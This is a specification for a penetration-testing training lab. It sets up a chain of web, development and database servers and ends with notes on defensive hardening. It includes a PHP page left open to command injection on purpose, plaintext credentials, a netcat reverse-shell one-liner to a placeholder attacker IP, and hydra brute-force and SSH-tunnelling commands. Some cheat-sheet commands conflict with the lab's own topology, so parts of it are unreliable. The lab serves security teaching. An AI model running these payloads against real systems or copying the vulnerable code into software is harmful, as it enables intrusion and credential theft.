### 🛡️ Lab 1: Remote Access Gauntlet - Full Specification

#### 1. Lab Overview & Learning Objectives

**Scenario:** You are a penetration tester tasked with assessing the security of "Falcon Industries." The company has a public-facing web server, but the true crown jewels (a sensitive database) reside on a secured internal network segment. Direct access is impossible; you must exploit misconfigurations and pivot through intermediary hosts.

**Core Competencies:**

- **Enumeration:** Identifying live hosts, open ports, and running services.
- **Credential Attacks:** Performing brute-force and dictionary attacks against SSH.
- **Exploitation (Misconfigurations):** Abusing weak SSH configurations and command injection vulnerabilities.
- **Shell Management:** Understanding and deploying reverse shells vs. bind shells.
- **Network Pivoting:** Using SSH Tunneling (Dynamic & Local) and tools like `proxychains` to route traffic through compromised hosts .

#### 2. Lab Environment & Network Topology

The virtual network consists of three primary machines. All machines are Linux-based (e.g., Ubuntu Server).

| Machine Name            | IP Address (NAT/Internal)  | Role / Description                                                           |
| :---------------------- | :------------------------- | :--------------------------------------------------------------------------- |
| **Kali Attacker**       | `192.168.10.100`           | Your attack workstation (provided by you).                                   |
| **Web-Server (Tier 1)** | `192.168.10.50` (External) | Public-facing web server with a hidden vulnerability.                        |
| **Dev-Server (Tier 2)** | `10.10.1.100` (Internal)   | Development server with weak SSH credentials. **Not routable from Kali.**    |
| **DB-Server (Tier 3)**  | `10.10.1.200` (Internal)   | Database server hosting the final flag. **Only accessible from Dev-Server.** |

**Network Diagram:**

```text
[ Kali ] ---> (192.168.10.0/24) ---> [ Web-Server (Tier 1) ]
                                         |
                                         +---> (10.10.1.0/24 Internal) ---> [ Dev-Server (Tier 2) ]
                                                                               |
                                                                               +---> [ DB-Server (Tier 3) ]
```

#### 3. Attack Phases & Configuration Details

**Phase 1: Initial Foothold via Web Server**

- **Vulnerability:** Command Injection in a diagnostic web tool.
- **Configuration:** The web server runs a simple PHP application (`status.php`) that executes `ping -c 4 <user_input>`. Input is not sanitized.
- **Objective:** Exploit this to establish a reverse shell back to your Kali machine.
- **Note:** Strict ingress firewall rules on this server prevent _incoming_ connections on ports other than 80 (HTTP), making a **bind shell** impossible. You must use a **reverse shell** .

**Phase 2: Credential Discovery & First Pivot (Web-Server → Dev-Server)**

- **Vulnerability:** Hardcoded credentials in a configuration file.
- **Configuration:** Once you have a reverse shell on the Web-Server, you can enumerate the local file system. A file named `db_backup.sh` in `/opt/scripts/` contains plaintext credentials for a developer (`devuser`).
- **Objective:** Discover the internal IP of the Dev-Server and the credentials. You must pivot to this new subnet using the Web-Server as a jump host.

**Phase 3: SSH Brute-Forcing & Second Pivot (Dev-Server → DB-Server)**

- **Vulnerability:** Weak SSH Password Policy / Credential Reuse.
- **Configuration:** The Dev-Server runs SSH on port **2222** (obscurity) but allows password authentication. The `devuser` has reused a weak password for the `dba` user on the DB-Server. However, you only have a _hint_ of the password pattern. You will need to use a tool like `hydra` or `ncrack` (piped through your pivot) to brute-force the SSH password for `dba@10.10.1.200` .
- **Objective:** Use SSH Local Port Forwarding (`-L`) to securely forward your brute-force attack traffic through the Dev-Server to the target DB-Server.

**Phase 4: Exfiltration & Proxy Pivoting (Final Step)**

- **Vulnerability:** SSH Dynamic Forwarding misuse.
- **Configuration:** After gaining access to the DB-Server, you discover that the flag is stored in a web-based admin panel that _only_ listens on the DB-Server's localhost (`127.0.0.1:5000`).
- **Objective:** You cannot directly access this web service. You must establish an SSH Dynamic Port Forward (`-D 1080`) from your Kali machine through the Dev-Server and the DB-Server. This creates a SOCKS proxy, allowing you to configure your browser (or `proxychains`) to access the internal web panel as if you were local to the target network .

#### 4. Detailed Configuration Snippets (for Lab Setup)

**A. Web-Server (`192.168.10.50`)**

- **SSH Misconfig (Secondary):** While not the primary entry vector, SSH on this box should have `PermitRootLogin yes` and `PasswordAuthentication yes` enabled as a fallback (though no valid creds exist yet).
- **Command Injection Site:** A virtual host pointing to `/var/www/html/app/status.php`.
  ```php
  // Vulnerable code snippet
  <?php
      if (isset($_POST['ip'])) {
          $ip = $_POST['ip'];
          // Vulnerable: No input sanitization
          system("ping -c 4 " . $ip);
      }
  ?>
  ```

**B. Dev-Server (`10.10.1.100`)**

- **SSH Configuration (`/etc/ssh/sshd_config`):**
  ```ini
  Port 2222
  PermitRootLogin no
  PasswordAuthentication yes
  AllowTcpForwarding yes  # Essential for pivoting to work
  ```
- **User Account:** `devuser` with a moderately strong password.

**C. DB-Server (`10.10.1.200`)**

- **User Account:** `dba` with a weak password (e.g., `password123` or something found in rockyou.txt).
- **Web Service:** A Python Flask app running on `127.0.0.1:5000` that contains the final lab flag.

#### 5. Tools & Command Cheat Sheet (Student Reference)

| Action                     | Tool/Command Example                               | Context                                                          |
| :------------------------- | :------------------------------------------------- | :--------------------------------------------------------------- |
| **Reverse Shell (Linux)**  | `nc -e /bin/sh <kali_ip> 4444`                     | From compromised Web-Server.                                     |
| **Upgrade to PTY Shell**   | `python3 -c 'import pty;pty.spawn("/bin/bash")'`   | To get a fully interactive TTY .                                 |
| **SSH Local Port Forward** | `ssh -L 4444:10.10.1.200:2222 devuser@10.10.1.100` | Run on **Kali**. Forwards local port 4444 to target SSH service. |
| **Brute-Force via Pivot**  | `hydra -l dba -P rockyou.txt ssh://127.0.0.1:4444` | Run on **Kali** against the forwarded port.                      |
| **SSH Dynamic Proxy**      | `ssh -D 1080 dba@10.10.1.200`                      | Run on **Kali** (assuming a multi-hop pivot).                    |
| **Use Proxy for Web**      | `proxychains firefox http://127.0.0.1:5000`        | Access the isolated web panel .                                  |

#### 6. Defensive Hardening Notes (Learning Summary)

After completing the lab, identify the security failures:

- **Tier 1 Failure:** Lack of input validation (Command Injection).
- **Tier 2 Failure:** Storing plaintext credentials in scripts; enabling `AllowTcpForwarding` without a strict business need .
- **Tier 3 Failure:** Weak/reused passwords; lack of network segmentation combined with a service listening on all interfaces without authentication.
- **Overall Failure:** Reliance on password-based authentication instead of SSH key pairs; lack of monitoring for unusual outbound tunnels .
